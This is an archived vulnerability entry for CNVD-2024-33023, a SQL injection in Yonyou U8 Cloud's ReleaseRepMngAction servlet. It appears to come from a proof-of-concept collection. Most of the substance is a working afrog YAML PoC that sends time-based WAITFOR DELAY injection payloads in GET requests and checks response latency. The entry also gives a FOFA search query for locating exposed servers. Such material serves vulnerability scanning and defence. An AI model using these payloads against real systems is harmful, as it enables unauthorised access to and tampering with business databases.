---
title: 'CNVD-2024-33023: Yonyou U8-Cloud ReleaseRepMngAction SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友U8 Cloud
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2024/CNVD-2024-33023.yaml
biupoc_url: https://poc.biu.life/ti/c2BW6G7MhLnUwcSEPItpBE3oiJJy7DkdFo8n9fZ3V_hqsbssqNdDy2TughO8_GN4EBbVfxTrHFz4HnJB0DQO6CQmKcSn5ebxMg6BZ5bKqINO1EWzpRw
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-33023
- https://pentest-tools.com/vulnerabilities-exploits/ufida-u8-cloud-sql-injection-cnvd-2024-33023_26054
- https://s4e.io/tools/ufida-u8-cloud-sql-injection-cnvd-2024-33023
- https://github.com/wy876/POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ReleaseRepMngAction%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0(CNVD-2024-33023).md
- https://cn-sec.com/archives/3639247.html
- https://ddpoc.com/DVB-2024-8619.html
- https://advisories.checkpoint.com/defense/advisories/public/2024/cpai-2024-0817.html/
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ReleaseRepMngAction%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0(CNVD-2024-33023).md
- https://security.yonyou.com/#/noticeInfo?id=573
---

# CNVD-2024-33023: Yonyou U8-Cloud ReleaseRepMngAction SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/c2BW6G7MhLnUwcSEPItpBE3oiJJy7DkdFo8n9fZ3V_hqsbssqNdDy2TughO8_GN4EBbVfxTrHFz4HnJB0DQO6CQmKcSn5ebxMg6BZ5bKqINO1EWzpRw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友U8 Cloud
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Yonyou U8-Cloud ReleaseRepMngAction interface has a SQL injection vulnerability (CNVD-2024-33023).The vulnerability allows attackers to execute arbitrary SQL statements through maliciously crafted requests.fofa: title=="U8C"

## PoC

```yaml
id: CNVD-2024-33023
info:
  name: Yonyou U8-Cloud ReleaseRepMngAction SQL Injection
  author: ZacharyZcR
  severity: critical
  verified: true
  description: |-
    Yonyou U8-Cloud ReleaseRepMngAction interface has a SQL injection vulnerability (CNVD-2024-33023).
    The vulnerability allows attackers to execute arbitrary SQL statements through maliciously crafted requests.
    fofa: title=="U8C"
  reference:
    - https://github.com/wy876/POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ReleaseRepMngAction%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0(CNVD-2024-33023).md
    - https://www.cnvd.org.cn/patchInfo/show/270651
  tags: cnvd,cnvd2024,yonyou,sqli
  created: 2024/12/30

rules:
  r0:
    request:
      method: GET
      path: /service/~iufo/com.ufida.web.action.ActionServlet?action=nc.ui.iufo.release.ReleaseRepMngAction&method=updateDelFlag&TableSelectedID=1%27);WAITFOR+DELAY+%270:0:10%27--
    expression: |
      response.status == 200 && 
      response.body.ibcontains(b"iUFO") && 
      response.latency <= 12000 &&  
      response.latency >= 10000
  r1:
    request:
      method: GET
      path: /service/~iufo/com.ufida.web.action.ActionServlet?action=nc.ui.iufo.release.ReleaseRepMngAction&method=updateDelFlag&TableSelectedID=1%27);WAITFOR+DELAY+%270:0:6%27--
    expression: |
      response.status == 200 && 
      response.body.ibcontains(b"iUFO") && 
      response.latency <= 8000 &&  
      response.latency >= 6000
  r2:
    request:
      method: GET
      path: /service/~iufo/com.ufida.web.action.ActionServlet?action=nc.ui.iufo.release.ReleaseRepMngAction&method=updateDelFlag&TableSelectedID=1%27);WAITFOR+DELAY+%270:0:10%27--
    expression: |
      response.status == 200 && 
      response.body.ibcontains(b"iUFO") && 
      response.latency <= 12000 &&  
      response.latency >= 10000
  r3:
    request:
      method: GET
      path: /service/~iufo/com.ufida.web.action.ActionServlet?action=nc.ui.iufo.release.ReleaseRepMngAction&method=updateDelFlag&TableSelectedID=1%27);WAITFOR+DELAY+%270:0:6%27--
    expression: |
      response.status == 200 && 
      response.body.ibcontains(b"iUFO") && 
      response.latency <= 8000 &&  
      response.latency >= 6000
expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_cnvd-2024-33023-yonyou-u8-cloud-releaserepmngaction-sql-injection.yaml`](../../pocs/2025/2025_cnvd-2024-33023-yonyou-u8-cloud-releaserepmngaction-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2024/CNVD-2024-33023.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-33023
- https://pentest-tools.com/vulnerabilities-exploits/ufida-u8-cloud-sql-injection-cnvd-2024-33023_26054
- https://s4e.io/tools/ufida-u8-cloud-sql-injection-cnvd-2024-33023
- https://github.com/wy876/POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ReleaseRepMngAction%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0(CNVD-2024-33023).md
- https://cn-sec.com/archives/3639247.html
- https://ddpoc.com/DVB-2024-8619.html
- https://advisories.checkpoint.com/defense/advisories/public/2024/cpai-2024-0817.html/
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ReleaseRepMngAction%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0(CNVD-2024-33023).md
- https://security.yonyou.com/#/noticeInfo?id=573
